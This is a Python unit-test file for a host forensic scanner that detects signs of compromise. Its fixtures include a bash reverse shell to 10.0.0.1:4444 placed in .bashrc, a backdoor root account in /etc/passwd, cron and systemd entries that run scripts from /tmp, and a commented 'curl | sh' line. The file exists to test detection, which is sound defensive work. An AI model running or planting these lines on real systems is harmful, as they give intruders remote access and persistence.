import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from analysis.host_rules import scan_host_files  # noqa: E402


def ids(files):
    return {finding["id"] for finding in scan_host_files(files)}


class HostRuleTests(unittest.TestCase):
    def test_attacks_are_found(self):
        self.assertIn("HOST-BAD-COMMAND", ids({"host/root/.bashrc": b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"}))
        self.assertIn("HOST-TEMP-EXEC", ids({"host/etc/cron.d/x": b"* * * * * root /tmp/a.sh\n"}))
        self.assertIn("HOST-EXTRA-UID0", ids({"host/etc/passwd": b"backdoor:x:0:0::/:/bin/sh\n"}))
        log = b"Failed password for root from 1.2.3.4 port 1\nAccepted password for root from 1.2.3.4 port 1\n"
        self.assertIn("HOST-LOGIN-AFTER-FAILURES", ids({"host/var/log/auth.log": log}))

    def test_normal_files_are_quiet(self):
        clean = {
            "host/etc/passwd": b"root:x:0:0::/root:/bin/bash\n",
            "host/etc/cron.d/job": b"# curl http://x | sh\n0 1 * * * root /usr/bin/curl -s http://localhost/health\n",
            "host/etc/profile": b"export TMPDIR=/tmp/\n",
        }
        self.assertEqual(ids(clean), set())

    def test_suid_rules(self):
        def index(path, mode=0o104755):
            row = {"path": path, "mode": mode, "uid": 0, "size": 1, "mtime": 1, "ctime": 1}
            return {"host/file_index.jsonl": (json.dumps(row) + "\n").encode()}

        def find(path):
            return [f for f in scan_host_files(index(path)) if f["id"] == "HOST-SUID-UNUSUAL"]

        self.assertEqual(find("/usr/local/bin/.helper")[0]["severity"], "HIGH")
        self.assertEqual(find("/tmp/rootsh")[0]["severity"], "HIGH")
        self.assertEqual(find("/opt/google/chrome/chrome-sandbox"), [])
        self.assertEqual(find("/opt/1Password/chrome-sandbox"), [])
        self.assertEqual(find("/opt/vendor/oddtool")[0]["severity"], "MEDIUM")

    def test_systemd_unit_running_from_tmp(self):
        unit = b"[Service]\nExecStart=/tmp/toolkit-lab-payload.sh\n"
        self.assertIn("HOST-TEMP-EXEC", ids({"host/etc/systemd/system/lab.service": unit}))
        self.assertEqual(ids({"host/etc/systemd/system/ok.service": b"[Service]\nExecStart=/usr/bin/sshd -D\n"}), set())


if __name__ == "__main__":
    unittest.main()
